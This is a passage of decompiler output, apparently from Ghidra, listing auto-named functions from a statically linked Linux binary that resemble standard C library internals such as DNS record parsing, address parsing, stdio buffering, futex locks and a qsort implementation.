      if (param_2 == pbVar3 + 1) {
        return -1;
      }
      lVar6 = (long)(int)((uVar5 & 0x3f) << 8 | (uint)pbVar3[1]);
      if (iVar10 < 0) {
        iVar10 = ((int)pbVar3 + 2) - (int)param_3;
      }
      if (lVar11 <= lVar6) {
        return -1;
      }
      pbVar2 = (byte *)(param_1 + lVar6);
LAB_00410222:
      lVar8 = lVar8 + 2;
      pbVar3 = pbVar2;
    } while (lVar8 < lVar11);
  }
  return -1;
}

// ---- FUN_00410320 @ 00410320 ----

undefined8 FUN_00410320(long param_1,int param_2,code *param_3,undefined8 param_4)

{
  int iVar1;
  int iVar2;
  byte *pbVar3;
  long lVar4;
  long lVar5;
  bool bVar6;
  
  if (param_2 < 0xc) {
    return 0xffffffff;
  }
  if ((*(byte *)(param_1 + 3) & 0xf) != 0) {
    return 0;
  }
  pbVar3 = (byte *)(param_1 + 0xc);
  iVar1 = (uint)*(byte *)(param_1 + 4) * 0x100 + (uint)*(byte *)(param_1 + 5);
  if (iVar1 != 0) {
    iVar1 = iVar1 + -1;
    do {
      for (; ((long)pbVar3 - param_1 < (long)param_2 && (*pbVar3 - 1 < 0x7f)); pbVar3 = pbVar3 + 1)
      {
      }
      if ((byte *)(param_1 + -6 + (long)param_2) < pbVar3) {
        return 0xffffffff;
      }
      pbVar3 = pbVar3 + (6 - (ulong)(*pbVar3 == 0));
      bVar6 = iVar1 != 0;
      iVar1 = iVar1 + -1;
    } while (bVar6);
  }
  iVar1 = (uint)*(byte *)(param_1 + 6) * 0x100 + (uint)*(byte *)(param_1 + 7);
  if (iVar1 != 0) {
    lVar4 = (long)param_2;
    iVar1 = iVar1 + -1;
    do {
      for (; ((long)pbVar3 - param_1 < lVar4 && (*pbVar3 - 1 < 0x7f)); pbVar3 = pbVar3 + 1) {
      }
      if ((byte *)(param_1 + -0xc + lVar4) < pbVar3) {
        return 0xffffffff;
      }
      pbVar3 = pbVar3 + (2 - (ulong)(*pbVar3 == 0));
      iVar2 = (uint)pbVar3[8] * 0x100 + (uint)pbVar3[9];
      lVar5 = (long)(iVar2 + 10);
      if ((param_1 + lVar4) - (long)pbVar3 < lVar5) {
        return 0xffffffff;
      }
      iVar2 = (*param_3)(param_4,pbVar3[1],pbVar3 + 10,iVar2,param_1,param_2);
      if (iVar2 < 0) {
        return 0xffffffff;
      }
      pbVar3 = pbVar3 + lVar5;
      bVar6 = iVar1 != 0;
      iVar1 = iVar1 + -1;
    } while (bVar6);
  }
  return 0;
}

// ---- FUN_004104a0 @ 004104a0 ----

void FUN_004104a0(void)

{
  syscall();
  FUN_00402b60(0x33);
  return;
}

// ---- FUN_004104d0 @ 004104d0 ----

undefined8 FUN_004104d0(undefined8 *param_1,undefined1 *param_2,int param_3)

{
  int iVar1;
  undefined8 uVar2;
  char *pcVar3;
  ulong uVar4;
  undefined1 *puVar5;
  long in_FS_OFFSET;
  undefined1 local_94 [4];
  char *local_90;
  undefined2 local_88;
  undefined1 local_78 [72];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_004122c0(param_2,local_94);
  if (iVar1 < 1) {
    pcVar3 = (char *)FUN_0040d820(param_2,0x25);
    puVar5 = param_2;
    if ((pcVar3 != (char *)0x0) && ((long)pcVar3 - (long)param_2 < 0x40)) {
      puVar5 = local_78;
      FUN_0040e220(puVar5,param_2);
      local_78[(long)pcVar3 - (long)param_2] = 0;
    }
    iVar1 = FUN_00412430(10,puVar5,&local_88);
    uVar2 = 0;
    if (iVar1 < 1) goto LAB_00410539;
    if (param_3 == 2) goto LAB_004106b0;
    FUN_0040e220(param_1 + 1,&local_88,0x10);
    *(undefined4 *)param_1 = 10;
    if (pcVar3 != (char *)0x0) {
      if ((int)pcVar3[1] - 0x30U < 10) {
        uVar4 = FUN_0040cef0(pcVar3 + 1,&local_90,10);
        if (*local_90 != '\0') goto LAB_00410638;
        if (uVar4 >> 0x20 == 0) goto LAB_00410627;
      }
      else {
        local_90 = pcVar3;
        if (*pcVar3 == '\0') goto LAB_00410625;
LAB_00410638:
        if ((char)local_88 == -2) {
          if ((local_88._1_1_ & 0xc0) == 0x80) goto LAB_0041064c;
        }
        else if ((local_88 & 0xfff) == 0x2ff) {
LAB_0041064c:
          uVar4 = FUN_00412220(pcVar3 + 1);
          if ((int)uVar4 != 0) goto LAB_00410627;
        }
      }
      uVar2 = 0xfffffffe;
      goto LAB_00410539;
    }
LAB_00410625:
    uVar4 = 0;
LAB_00410627:
    *(int *)((long)param_1 + 4) = (int)uVar4;
  }
  else {
    if (param_3 == 10) {
LAB_004106b0:
      uVar2 = 0xfffffffb;
      goto LAB_00410539;
    }
    FUN_0040e220(param_1 + 1,local_94,4);
    *param_1 = 2;
  }
  uVar2 = 1;
LAB_00410539:
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar2;
}

// ---- FUN_004106c0 @ 004106c0 ----

undefined8 FUN_004106c0(int param_1,undefined8 *param_2,int param_3)

{
  undefined8 uVar1;
  long in_FS_OFFSET;
  undefined8 local_58;
  undefined8 uStack_50;
  undefined8 local_48;
  ulong uStack_40;
  undefined8 local_38;
  ulong uStack_30;
  undefined8 local_28;
  long local_20;
  
  local_58 = *param_2;
  uStack_50 = param_2[1];
  local_28 = param_2[6];
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  local_48 = param_2[2];
  local_38 = param_2[4];
  uStack_40 = param_2[3] & 0xffffffff;
  uStack_30 = param_2[5] & 0xffffffff;
  uVar1 = thunk_FUN_0040e470(0x2f,(long)param_1,&local_58,(long)param_3,0,0,0);
  uVar1 = FUN_00402b60(uVar1);
  *param_2 = local_58;
  param_2[1] = uStack_50;
  param_2[6] = local_28;
  param_2[2] = local_48;
  param_2[3] = uStack_40;
  param_2[4] = local_38;
  param_2[5] = uStack_30;
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
  FUN_004027a0();
}

// ---- FUN_00410780 @ 00410780 ----
void FUN_00410780(int param_1)

{
  long lVar1;
  char cVar2;
  long *in_FS_OFFSET;
  
  if (param_1 != 0) {
    FUN_0040e420(&DAT_0041677c);
    return;
  }
  lVar1 = *in_FS_OFFSET;
  syscall();
  *(undefined8 *)(lVar1 + 0x98) = 0;
  *(undefined4 *)(lVar1 + 0x30) = 0xda;
  cVar2 = DAT_00416163;
  _DAT_00416770 = 0;
  *(undefined8 *)(lVar1 + 0x90) = 0;
  _DAT_00416164 = 0;
  *(long *)(lVar1 + 0x10) = lVar1;
  *(long *)(lVar1 + 0x18) = lVar1;
  if (cVar2 == '\0') {
    FUN_0040e420(&DAT_0041677c);
    FUN_00408ea0(1);
    return;
  }
  DAT_00416163 = 0xff;
  FUN_0040e420(&DAT_0041677c);
  FUN_00408ea0(1);
  return;
}

// ---- FUN_00410830 @ 00410830 ----

void FUN_00410830(void)

{
  long in_FS_OFFSET;
  undefined1 local_a8 [136];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_00409150(local_a8);
  FUN_0040e340(&DAT_0041677c);
  syscall();
  FUN_00410780(0x39);
  FUN_00409190(local_a8);
  FUN_00402b60(0x39);
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_004108b0 @ 004108b0 ----
undefined1  [16] FUN_004108b0(ulong param_1)

{
  uint *puVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  long *in_FS_OFFSET;
  undefined1 auVar6 [16];
  
  uVar2 = *(uint *)(*in_FS_OFFSET + 0x30);
  uVar4 = 0;
  if ((*(uint *)(param_1 + 0x8c) & 0xbfffffff) != uVar2) {
    puVar1 = (uint *)(param_1 + 0x8c);
    LOCK();
    uVar4 = *(uint *)(param_1 + 0x8c);
    if (uVar4 == 0) {
      *(uint *)(param_1 + 0x8c) = uVar2;
      uVar4 = 0;
    }
    UNLOCK();
    if (uVar4 != 0) {
      LOCK();
      uVar4 = *(uint *)(param_1 + 0x8c);
      if (uVar4 == 0) {
        *(uint *)(param_1 + 0x8c) = uVar2 | 0x40000000;
        uVar4 = 0;
      }
      UNLOCK();
      while (uVar4 != 0) {
        uVar5 = uVar4 | 0x40000000;
        param_1 = (ulong)uVar5;
        if ((uVar4 & 0x40000000) == 0) {
          LOCK();
          uVar3 = *puVar1;
          if (uVar4 == uVar3) {
            *puVar1 = uVar5;
            uVar3 = uVar4;
          }
          UNLOCK();
          if (uVar3 == uVar4) goto LAB_00410947;
        }
        else {
LAB_00410947:
          param_1 = (ulong)(int)uVar5;
          syscall();
        }
        LOCK();
        uVar4 = *puVar1;
        if (uVar4 == 0) {
          *puVar1 = uVar2 | 0x40000000;
          uVar4 = 0;
        }
        UNLOCK();
      }
    }
    uVar4 = 1;
  }
  auVar6._4_4_ = 0;
  auVar6._0_4_ = uVar4;
  auVar6._8_8_ = param_1;
  return auVar6;
}

// ---- FUN_00410970 @ 00410970 ----
undefined1  [16] FUN_00410970(long param_1)

{
  uint uVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  
  LOCK();
  uVar1 = *(uint *)(param_1 + 0x8c);
  *(uint *)(param_1 + 0x8c) = 0;
  uVar2 = (ulong)uVar1;
  UNLOCK();
  if ((uVar1 & 0x40000000) != 0) {
    uVar2 = 0xca;
    param_1 = 1;
    syscall();
  }
  auVar3._8_8_ = param_1;
  auVar3._0_8_ = uVar2;
  return auVar3;
}

// ---- FUN_004109c0 @ 004109c0 ----

ulong FUN_004109c0(long param_1,byte param_2)

{
  byte *pbVar1;
  int iVar2;
  byte *pbVar3;
  long lVar4;
  ulong uVar5;
  long in_FS_OFFSET;
  byte local_11;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  pbVar3 = *(byte **)(param_1 + 0x20);
  local_11 = param_2;
  if (pbVar3 == (byte *)0x0) {
    iVar2 = FUN_00410b90();
    if (iVar2 == 0) {
      pbVar3 = *(byte **)(param_1 + 0x20);
      goto LAB_004109e8;
    }
  }
  else {
LAB_004109e8:
    pbVar1 = *(byte **)(param_1 + 0x28);
    if (pbVar1 != pbVar3) {
      uVar5 = (ulong)local_11;
      if ((uint)local_11 != *(uint *)(param_1 + 0x90)) {
        *(byte **)(param_1 + 0x28) = pbVar1 + 1;
        *pbVar1 = local_11;
        goto LAB_00410a13;
      }
    }
    lVar4 = (**(code **)(param_1 + 0x48))(param_1,&local_11,1);
    if (lVar4 == 1) {
      uVar5 = (ulong)local_11;
      goto LAB_00410a13;
    }
  }
  uVar5 = 0xffffffff;
LAB_00410a13:
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar5;
  }
  FUN_004027a0();
}

// ---- FUN_00410b90 @ 00410b90 ----

undefined8 FUN_00410b90(uint *param_1)

{
  long lVar1;
  
  param_1[0x22] = param_1[0x22] - 1 | param_1[0x22];
  if ((*param_1 & 8) == 0) {
    lVar1 = *(long *)(param_1 + 0x16);
    *(undefined1 (*) [16])(param_1 + 2) = (undefined1  [16])0x0;
    *(long *)(param_1 + 0xe) = lVar1;
    *(long *)(param_1 + 8) = *(long *)(param_1 + 0x18) + lVar1;
    *(long *)(param_1 + 10) = lVar1;
    return 0;
  }
  *param_1 = *param_1 | 0x20;
  return 0xffffffff;
}

// ---- FUN_00410bf0 @ 00410bf0 ----

ulong FUN_00410bf0(long param_1)

{
  int iVar1;
  long lVar2;
  ulong uVar3;
  long in_FS_OFFSET;
  byte local_21;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_004128b0();
  if (iVar1 == 0) {
    lVar2 = (**(code **)(param_1 + 0x40))(param_1,&local_21,1);
    if (lVar2 == 1) {
      uVar3 = (ulong)local_21;
      goto LAB_00410c2f;
    }
  }
  uVar3 = 0xffffffff;
LAB_00410c2f:
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar3;
  }
  FUN_004027a0();
}

// ---- FUN_00410c60 @ 00410c60 ----

ulong FUN_00410c60(long param_1,ulong param_2,long param_3)

{
  int iVar1;
  long lVar2;
  ulong uVar3;
  ulong uVar4;
  long lVar5;
  
  lVar2 = *(long *)(param_3 + 0x20);
  if (lVar2 == 0) {
    iVar1 = FUN_00410b90(param_3);
    if (iVar1 != 0) {
      return 0;
    }
    lVar2 = *(long *)(param_3 + 0x20);
  }
  lVar5 = *(long *)(param_3 + 0x28);
  if ((ulong)(lVar2 - lVar5) < param_2) {
    uVar4 = (**(code **)(param_3 + 0x48))(param_3,param_1,param_2);
    return uVar4;
  }
  uVar4 = param_2;
  uVar3 = param_2;
  if (-1 < *(int *)(param_3 + 0x90)) {
    for (; uVar4 != 0; uVar4 = uVar4 - 1) {
      if (*(char *)(param_1 + -1 + uVar4) == '\n') {
        uVar3 = (**(code **)(param_3 + 0x48))(param_3,param_1);
        if (uVar3 < uVar4) {
          return uVar3;
        }
        lVar5 = *(long *)(param_3 + 0x28);
        param_1 = param_1 + uVar4;
        uVar3 = param_2 - uVar4;
        break;
      }
    }
  }
  FUN_0040e220(lVar5,param_1,uVar3);
  *(long *)(param_3 + 0x28) = *(long *)(param_3 + 0x28) + uVar3;
  return param_2;
}

// ---- FUN_00410d60 @ 00410d60 ----

void FUN_00410d60(ulong param_1,long *param_2,int param_3)

{
  long *plVar1;
  long *plVar2;
  undefined1 *puVar3;
  ulong uVar4;
  long in_FS_OFFSET;
  undefined1 local_148 [264];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_3 != 1) {
    puVar3 = local_148;
    plVar1 = param_2 + param_3;
    *plVar1 = (long)puVar3;
    if (param_1 != 0) {
      while( true ) {
        uVar4 = 0x100;
        if (param_1 < 0x101) {
          uVar4 = param_1;
        }
        FUN_0040e220(puVar3,*param_2,uVar4);
        plVar2 = param_2;
        do {
          FUN_0040e220(*plVar2,plVar2[1],uVar4);
          *plVar2 = *plVar2 + uVar4;
          plVar2 = plVar2 + 1;
        } while (plVar1 != plVar2);
        param_1 = param_1 - uVar4;
        if (param_1 == 0) break;
        puVar3 = (undefined1 *)*plVar1;
      }
    }
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return;
}

// ---- FUN_00410e30 @ 00410e30 ----

void FUN_00410e30(long param_1,long param_2,code *param_3,undefined8 param_4,int param_5,
                 long param_6)

{
  long lVar1;
  int iVar2;
  ulong uVar3;
  long lVar4;
  long in_FS_OFFSET;
  long *local_3e0;
  long local_3c8 [113];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_3c8[0] = param_1;
  if (param_5 < 2) {
    uVar3 = 1;
  }
  else {
    uVar3 = 1;
    lVar4 = param_1;
    while( true ) {
      lVar1 = lVar4 + -param_2;
      lVar4 = lVar4 + (-param_2 - *(long *)(param_6 + -0x10 + (long)param_5 * 8));
      iVar2 = (*param_3)(param_1,lVar4,param_4);
      if ((-1 < iVar2) && (iVar2 = (*param_3)(param_1,lVar1,param_4), -1 < iVar2)) {
        uVar3 = uVar3 & 0xffffffff;
        goto LAB_00410f4b;
      }
      iVar2 = (*param_3)(lVar4,lVar1,param_4);
      if (iVar2 < 0) {
        param_5 = param_5 + -2;
        local_3c8[uVar3] = lVar1;
        lVar4 = lVar1;
      }
      else {
        param_5 = param_5 + -1;
        local_3c8[uVar3] = lVar4;
      }
      if (param_5 < 2) break;
      uVar3 = uVar3 + 1;
    }
    uVar3 = (ulong)((int)uVar3 + 1);
  }
LAB_00410f4b:
  local_3e0 = local_3c8;
  FUN_00410d60(param_2,local_3e0,uVar3);
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return;
}

// ---- FUN_00410fa0 @ 00410fa0 ----

void FUN_00410fa0(long param_1,long param_2,code *param_3,undefined8 param_4,ulong *param_5,
                 int param_6,uint param_7,long param_8)

{
  long lVar1;
  int iVar2;
  byte bVar3;
  uint uVar4;
  ulong uVar5;
  ulong uVar6;
  long lVar7;
  long lVar8;
  long lVar9;
  long in_FS_OFFSET;
  undefined4 local_3fc;
  ulong local_3d8;
  uint local_3d0;
  int local_3cc;
  long local_3c8 [113];
  long local_40;
  
  lVar7 = 1;
  local_3d8 = param_5[1];
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar6 = *param_5;
  lVar8 = param_1;
  local_3cc = param_6;
  local_3c8[0] = param_1;
  local_3d0 = param_7;
  while ((local_3fc = (undefined4)lVar7, uVar6 != 1 || (local_3d8 != 0))) {
    while( true ) {
      uVar5 = local_3d8;
      lVar9 = lVar8 - *(long *)(param_8 + (long)local_3cc * 8);
      iVar2 = (*param_3)(lVar9,param_1,param_4);
      if (iVar2 < 1) goto LAB_00411227;
      if (((local_3d0 & 1) == 0) && (1 < local_3cc)) {
        lVar1 = *(long *)(param_8 + -0x10 + (long)local_3cc * 8);
        iVar2 = (*param_3)(lVar8 + -param_2,lVar9,param_4);
        if ((-1 < iVar2) ||
           (iVar2 = (*param_3)((-param_2 - lVar1) + lVar8,lVar9,param_4), -1 < iVar2))
        goto LAB_00411186;
      }
      local_3c8[lVar7] = lVar9;
      lVar8 = 0;
      if (uVar6 - 1 != 0) {
        for (; (uVar6 - 1 >> lVar8 & 1) == 0; lVar8 = lVar8 + 1) {
        }
      }
      uVar4 = (uint)lVar8;
      lVar8 = lVar9;
      if (uVar4 == 0) {
        lVar9 = 0;
        if (local_3d8 != 0) {
          for (; (local_3d8 >> lVar9 & 1) == 0; lVar9 = lVar9 + 1) {
          }
        }
        uVar4 = (int)lVar9 + 0x40;
        if (uVar4 == 0x40) goto LAB_0041103c;
      }
      local_3cc = local_3cc + uVar4;
      bVar3 = (byte)uVar4;
      if (uVar4 < 0x40) break;
      lVar7 = lVar7 + 1;
      local_3d0 = 0;
      local_3fc = (undefined4)lVar7;
      local_3d8 = 0;
      uVar6 = uVar5 >> (bVar3 & 0x3f);
      if (uVar6 == 1) goto LAB_00411186;
    }
    uVar5 = local_3d8 << (-bVar3 & 0x3f);
    local_3d8 = local_3d8 >> (bVar3 & 0x3f);
    uVar6 = uVar6 >> (bVar3 & 0x3f) | uVar5;
LAB_0041103c:
    lVar7 = lVar7 + 1;
    local_3d0 = 0;
  }
LAB_00411227:
  if (local_3d0 == 0) {
LAB_00411186:
    FUN_00410d60(param_2,local_3c8,local_3fc);
    if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
      FUN_00410e30(lVar8,param_2,param_3,param_4,local_3cc,param_8);
      return;
    }
  }
  else if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_00411280 @ 00411280 ----

void FUN_00411280(ulong param_1,long param_2,ulong param_3,undefined8 param_4,undefined8 param_5)

{
  long lVar1;
  char cVar2;
  ulong uVar3;
  ulong uVar4;
  byte bVar5;
  uint uVar6;
  ulong uVar7;
  ulong *puVar8;
  ulong uVar9;
  int iVar10;
  ulong uVar11;
  int iVar12;
  long in_FS_OFFSET;
  ulong local_378;
  ulong *local_370;
  ulong *local_368;
  ulong local_358;
  ulong local_350;
  ulong local_348 [97];
  long local_40;
  
  uVar9 = param_2 * param_3;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if (uVar9 == 0) {
LAB_00411650:
    if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
      FUN_004027a0();
    }
    return;
  }
  local_348[2] = param_3 * 3;
  uVar11 = (uVar9 - param_3) + param_1;
  local_348[0] = param_3;
  local_348[1] = param_3;
  if (local_348[2] < uVar9) {
    uVar4 = local_348[2];
    uVar7 = param_3;
    puVar8 = local_348;
    do {
      uVar3 = uVar4;
      uVar4 = uVar3 + param_3 + uVar7;
      puVar8[3] = uVar4;
      uVar7 = uVar3;
      puVar8 = puVar8 + 1;
    } while (uVar4 < uVar9);
  }
  local_368 = local_348;
  if (param_1 < uVar11) {
    iVar10 = 1;
    uVar9 = 1;
    local_378 = 0;
    do {
      uVar4 = local_378;
      if ((~(uint)uVar9 & 3) == 0) {
LAB_00411425:
        FUN_00410e30(param_1,param_3,param_4,param_5,iVar10,local_368);
        local_378 = uVar4 >> 2;
        uVar4 = uVar4 << 0x3e | uVar9 >> 2;
        iVar10 = iVar10 + 2;
      }
      else {
        while( true ) {
          iVar12 = iVar10 + -1;
          if (local_348[iVar12] < uVar11 - param_1) {
            FUN_00410e30(param_1,param_3,param_4,param_5,iVar10,local_368);
          }
          else {
            local_350 = local_378;
            local_358 = uVar9;
            FUN_00410fa0(param_1,param_3,param_4,param_5,&local_358,iVar10,0,local_368);
          }
          if (iVar10 == 1) {
            param_1 = param_1 + param_3;
            local_378 = local_378 << 1 | uVar9 >> 0x3f;
            uVar9 = uVar9 * 2 + 1;
            if (uVar11 <= param_1) {
              iVar10 = 0;
              goto LAB_00411488;
            }
            iVar10 = 0;
            uVar4 = local_378;
            goto LAB_00411425;
          }
          if (iVar12 < 0x40) break;
          cVar2 = (char)iVar10;
          param_1 = param_1 + param_3;
          iVar10 = 1;
          local_378 = uVar9 << (cVar2 + 0xbfU & 0x3f);
          uVar9 = 1;
          if (uVar11 <= param_1) {
            uVar9 = 1;
            iVar10 = 1;
            goto LAB_00411488;
          }
        }
        iVar10 = 1;
        bVar5 = (byte)iVar12;
        uVar4 = uVar9 << (bVar5 & 0x3f);
        local_378 = local_378 << (bVar5 & 0x3f) | uVar9 >> (-bVar5 & 0x3f);
      }
      uVar9 = uVar4 | 1;
      param_1 = param_1 + param_3;
    } while (param_1 < uVar11);
  }
  else {
    local_378 = 0;
    uVar9 = 1;
    iVar10 = 1;
  }
LAB_00411488:
  local_370 = &local_358;
  local_358 = uVar9;
  local_350 = local_378;
  FUN_00410fa0(param_1,param_3,param_4,param_5,local_370,iVar10,0);
  if (iVar10 == 1) goto LAB_0041163c;
joined_r0x0041151a:
  do {
    if (iVar10 < 2) goto LAB_0041160b;
    iVar12 = iVar10 + -2;
    uVar11 = param_1 - param_3;
    local_378 = uVar9 >> 0x3e | local_378 << 2;
    uVar4 = (uVar9 << 2) >> 1 ^ 3;
    local_358 = uVar4 | (uVar9 >> 0x3e) << 0x3f;
    local_350 = local_378 >> 1;
    FUN_00410fa0(param_1 - (local_348[iVar12] + param_3),param_3,param_4,param_5,local_370,
                 iVar10 + -1,1,local_368);
    uVar9 = uVar4 * 2 + 1;
    local_358 = uVar9;
    local_350 = local_378;
    FUN_00410fa0(uVar11,param_3,param_4,param_5,local_370,iVar12,1,local_368);
    param_1 = uVar11;
    iVar10 = iVar12;
  } while (iVar12 != 1);
  iVar10 = 1;
LAB_0041160b:
  lVar1 = 0;
  if (uVar9 - 1 != 0) {
    for (; (uVar9 - 1 >> lVar1 & 1) == 0; lVar1 = lVar1 + 1) {
    }
  }
  uVar6 = (uint)lVar1;
  if (uVar6 == 0) {
    lVar1 = 0;
    if (local_378 != 0) {
      for (; (local_378 >> lVar1 & 1) == 0; lVar1 = lVar1 + 1) {
      }
    }
    uVar6 = (int)lVar1 + 0x40;
    if (uVar6 != 0x40) goto LAB_00411740;
  }
  else {
LAB_00411740:
    iVar10 = iVar10 + uVar6;
    bVar5 = (byte)uVar6;
    if (0x3f < uVar6) {
      uVar9 = local_378 >> (bVar5 & 0x3f);
      param_1 = param_1 - param_3;
      local_378 = 0;
      if (iVar10 == 1) {
        if (uVar9 == 1) goto LAB_00411650;
        goto LAB_0041160b;
      }
      goto joined_r0x0041151a;
    }
    uVar11 = local_378 << (-bVar5 & 0x3f);
    local_378 = local_378 >> (bVar5 & 0x3f);
    uVar9 = uVar11 | uVar9 >> (bVar5 & 0x3f);
  }
  param_1 = param_1 - param_3;
  if (iVar10 != 1) goto joined_r0x0041151a;
LAB_0041163c:
  if ((uVar9 == 1) && (local_378 == 0)) goto LAB_00411650;
  goto LAB_0041160b;
}

// ---- FUN_00411820 @ 00411820 ----

char * FUN_00411820(long param_1,char param_2,long param_3)

{
  char *pcVar1;
  char *pcVar2;
  
  pcVar1 = (char *)(param_1 + -1 + param_3);
  do {
    pcVar2 = pcVar1;
    if (pcVar2 == (char *)(param_1 + -1)) {
      return (char *)0x0;
    }
    pcVar1 = pcVar2 + -1;
  } while (*pcVar2 != param_2);
  return pcVar2;
}

// ---- FUN_00411860 @ 00411860 ----

void FUN_00411860(ulong *param_1,ulong *param_2)

{
  char cVar1;
  ulong uVar2;
  ulong uVar3;
  
  if ((((uint)param_1 ^ (uint)param_2) & 7) == 0) {
    for (; ((ulong)param_2 & 7) != 0; param_2 = (ulong *)((long)param_2 + 1)) {
      uVar2 = *param_2;
      *(char *)param_1 = (char)uVar2;
      if ((char)uVar2 == '\0') {
        return;
      }
      param_1 = (ulong *)((long)param_1 + 1);
    }
    uVar2 = *param_2;
    uVar3 = uVar2 + 0xfefefefefefefeff & ~uVar2;
    while ((uVar3 & 0x8080808080808080) == 0) {
      param_2 = param_2 + 1;
      *param_1 = uVar2;
      param_1 = param_1 + 1;
      uVar2 = *param_2;
      uVar3 = uVar2 + 0xfefefefefefefeff & ~uVar2;
    }
  }
  uVar2 = *param_2;
  *(char *)param_1 = (char)uVar2;
  if ((char)uVar2 != '\0') {
    do {
      cVar1 = *(char *)((long)param_2 + 1);
      param_2 = (ulong *)((long)param_2 + 1);
      param_1 = (ulong *)((long)param_1 + 1);
      *(char *)param_1 = cVar1;
    } while (cVar1 != '\0');
    return;
  }
  return;
}

// ---- FUN_00411950 @ 00411950 ----
long FUN_00411950(undefined8 param_1,int param_2,undefined4 param_3,long *param_4,int param_5)

{
  int iVar1;
  long lVar2;
  long *plVar3;
  long in_FS_OFFSET;
  long lVar4;
  long local_38;
  long lStack_30;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_4 == (long *)0x0) {
    plVar3 = (long *)0x0;
LAB_004119e9:
    iVar1 = thunk_FUN_0040e470(0xca,param_1,(ulong)(param_5 != 0) << 7,(long)param_2,plVar3,0,0);
    if (iVar1 == -0x26) {
      iVar1 = thunk_FUN_0040e470(0xca,param_1,0,(long)param_2,plVar3,0,0);
    }
    if (iVar1 == -4) {
      lVar2 = (ulong)(DAT_00416778 != 0) << 2;
      goto LAB_00411a42;
    }
    if (iVar1 != -0x6e) {
      lVar2 = 0;
      if (iVar1 == -0x7d) {
        lVar2 = 0x7d;
      }
      goto LAB_00411a42;
    }
LAB_00411a75:
    lVar2 = 0x6e;
  }
  else {
    if ((ulong)param_4[1] < 1000000000) {
      plVar3 = &local_38;
      iVar1 = FUN_0040e640(param_3,plVar3);
      if (iVar1 == 0) {
        lVar4 = *param_4 - local_38;
        lStack_30 = param_4[1] - lStack_30;
        lVar2 = lVar4;
        if (lStack_30 < 0) {
          lVar2 = lVar4 + _DAT_004142b0;
          lStack_30 = lStack_30 + _UNK_004142b8;
          lVar4 = (*param_4 - local_38) + -1;
        }
        local_38 = lVar2;
        if (-1 < lVar4) goto LAB_004119e9;
        goto LAB_00411a75;
      }
    }
    lVar2 = 0x16;
  }
LAB_00411a42:
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return lVar2;
  }
  FUN_004027a0();
}

// ---- FUN_00411b00 @ 00411b00 ----

undefined4
FUN_00411b00(undefined8 param_1,undefined4 param_2,undefined4 param_3,undefined8 param_4,
            undefined4 param_5)

{
  undefined4 uVar1;
  long in_FS_OFFSET;
  undefined4 local_24;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_0040e5c0(1,&local_24);
  uVar1 = FUN_00411950(param_1,param_2,param_3,param_4,param_5);
  FUN_0040e5c0(local_24,0);
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
  FUN_004027a0();
}

// ---- FUN_00411b80 @ 00411b80 ----

void FUN_00411b80(uint *param_1,undefined8 param_2)

{
  uint uVar1;
  int iVar2;
  ulong uVar3;
  
  iVar2 = FUN_00411c10();
  if (iVar2 == 0x10) {
    iVar2 = 100;
    do {
      if ((*param_1 == 0) || (param_1[1] != 0)) break;
      iVar2 = iVar2 + -1;
    } while (iVar2 != 0);
    do {
      do {
        iVar2 = FUN_00411c10(param_1);
        if (iVar2 != 0x10) {
          return;
        }
        uVar1 = *param_1;
      } while (uVar1 == 0);
      LOCK();
      param_1[1] = param_1[1] + 1;
      UNLOCK();
      LOCK();
      if (uVar1 == *param_1) {
        *param_1 = uVar1 | 0x80000000;
      }
      UNLOCK();
      uVar3 = FUN_00411b00(param_1,uVar1 | 0x80000000,0,param_2,param_1[2] ^ 0x80);
      LOCK();
      param_1[1] = param_1[1] - 1;
      UNLOCK();
    } while ((uVar3 & 0xfffffffb) == 0);
  }
  return;
}

// ---- FUN_00411c10 @ 00411c10 ----

long FUN_00411c10(int *param_1)

{
  int iVar1;
  
  LOCK();
  iVar1 = *param_1;
  if (iVar1 == 0) {
    *param_1 = 0x7fffffff;
    iVar1 = 0;
  }
  UNLOCK();
  return (ulong)(iVar1 != 0) << 4;
}

// ---- FUN_00411c2b @ 00411c2b ----

undefined8 FUN_00411c2b(void)

{
  syscall();
  return 0x9e;
}

// ---- FUN_00411c40 @ 00411c40 ----

void FUN_00411c40(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  
  iVar1 = FUN_00412970(0,0,param_1,param_2);
  FUN_00402b60((long)-iVar1);
  return;
}

// ---- FUN_00411c80 @ 00411c80 ----

byte * FUN_00411c80(undefined1 (*param_1) [16],undefined8 *param_2,byte *param_3,uint *param_4)

{
  uint *puVar1;
  byte bVar2;
  undefined4 *puVar3;
  uint *puVar4;
  uint *puVar5;
  undefined1 (*pauVar6) [16];
  byte *pbVar7;
  uint uVar8;
  uint uVar9;
